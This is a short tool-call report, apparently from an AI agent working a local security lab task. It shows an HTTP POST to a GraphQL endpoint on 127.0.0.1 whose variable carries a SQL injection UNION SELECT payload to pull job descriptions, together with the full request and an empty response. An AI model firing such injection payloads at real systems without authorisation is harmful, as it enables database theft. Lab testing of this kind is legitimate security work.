# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: sqli_variables_extract_descrip
- **Call ID**: 3Iiat4v1cFkWKi9X8DevwMj6nnf

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"query($j:String!){jobs(jobType:$j){id type}}","variables":{"j":"normal'''' UNION SELECT id,2,description,4 FROM jobs-- "}}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (362 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 130

{"query":"query($j:String!){jobs(jobType:$j){id type}}","variables":{"j":"normal'' UNION SELECT id,2,description,4 FROM jobs-- "}}
[info] remote 127.0.0.1:32809 is open
[info] dns: 99ns, connect: 298.927µs, server: 3.551152ms, total: 4.654667ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] request packet [size:362] saved to /home/djx/yakit-projects/temp/http-request-1453689884.txt
[info] response packet [size:147] saved to /home/djx/yakit-projects/temp/http-response-1856760419.txt
[info] response packet (147 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:07:33 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}
``````````

## STDERR

(empty)
